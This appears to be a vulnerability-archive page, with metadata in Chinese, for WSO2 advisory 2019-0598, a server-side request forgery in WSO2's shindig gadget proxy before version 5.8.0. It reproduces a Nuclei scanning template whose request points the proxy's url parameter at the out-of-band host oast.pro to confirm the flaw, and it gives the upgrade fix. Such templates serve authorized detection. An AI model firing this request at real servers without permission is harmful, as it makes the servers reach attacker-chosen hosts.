---
title: 'WSO2-2019-0598: WSO2 <5.8.0 - Server Side Request Forgery'
cve: ''
severity: 中危
type: ''
vendor: wso2
product: WSO2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/WSO2-2019-0598.yaml
biupoc_url: https://poc.biu.life/ti/QXC_rKMipLx4Hm1Ob4YkbKlmjYofhpXwHPJHAlB5qTNrqo8JnRGEVo981UHM-5w0m52ImqtvTR9IVRQCIfOChZDyPVqdB4BACa2zMeq6_Q
references:
- https://security.docs.wso2.com/en/latest/security-announcements/security-advisories/2019/WSO2-2019-0598/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/WSO2-2019-0598.yaml
- https://peiqi.wgpsec.org/wiki/webapp/WSO2/WSO2%20proxy%20SSRF%E6%BC%8F%E6%B4%9E%20WSO2-2019-0598.html
- https://s4e.io/tools/wso2-server-side-request-forgery
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/WSO2-2019-0598.yaml
---

# WSO2-2019-0598: WSO2 <5.8.0 - Server Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QXC_rKMipLx4Hm1Ob4YkbKlmjYofhpXwHPJHAlB5qTNrqo8JnRGEVo981UHM-5w0m52ImqtvTR9IVRQCIfOChZDyPVqdB4BACa2zMeq6_Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WSO2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WSO2 prior to version 5.8.0 is susceptible to a server-side request forgery vulnerability. This vulnerability can be exploited by misusing the UI gadgets loading capability of the shindig web application. An attacker can alter a specific URL in the request causing the server to initiate a GET request to the altered URL.

## PoC

```yaml
id: WSO2-2019-0598

info:
  name: WSO2 <5.8.0 - Server Side Request Forgery
  author: Amnotacat
  severity: medium
  description: |
    WSO2 prior to version 5.8.0 is susceptible to a server-side request forgery vulnerability. This vulnerability can be exploited by misusing the UI gadgets loading capability of the shindig web application. An attacker can alter a specific URL in the request causing the server to initiate a GET request to the altered URL.
  remediation: |
    Upgrade the product version to 5.8.0 or higher.
  reference:
    - https://docs.wso2.com/display/Security/Security+Advisory+WSO2-2019-0598
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 6.8
    cwe-id: CWE-918
  metadata:
    max-request: 1
  tags: ssrf,wso2,shindig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/shindig/gadgets/proxy?container=default&url=http://oast.pro"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Interactsh Server"

      - type: status
        status:
          - 200
# digest: 490a00463044022015641a9b7546f66c8b2e05a6e6aa362b7dfcb505d1642dd0537d3057db62f63002203caa43bb4112288ceffd7741ff09dcac184f98a3991627f0999d2d11fcc07a37:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wso2-2019-0598-wso2-5-8-0-server-side-request-forgery.yaml`](../../pocs/2025/2025_wso2-2019-0598-wso2-5-8-0-server-side-request-forgery.yaml)


## 参考链接

- https://security.docs.wso2.com/en/latest/security-announcements/security-advisories/2019/WSO2-2019-0598/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/WSO2-2019-0598.yaml
- https://peiqi.wgpsec.org/wiki/webapp/WSO2/WSO2%20proxy%20SSRF%E6%BC%8F%E6%B4%9E%20WSO2-2019-0598.html
- https://s4e.io/tools/wso2-server-side-request-forgery
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/WSO2-2019-0598.yaml
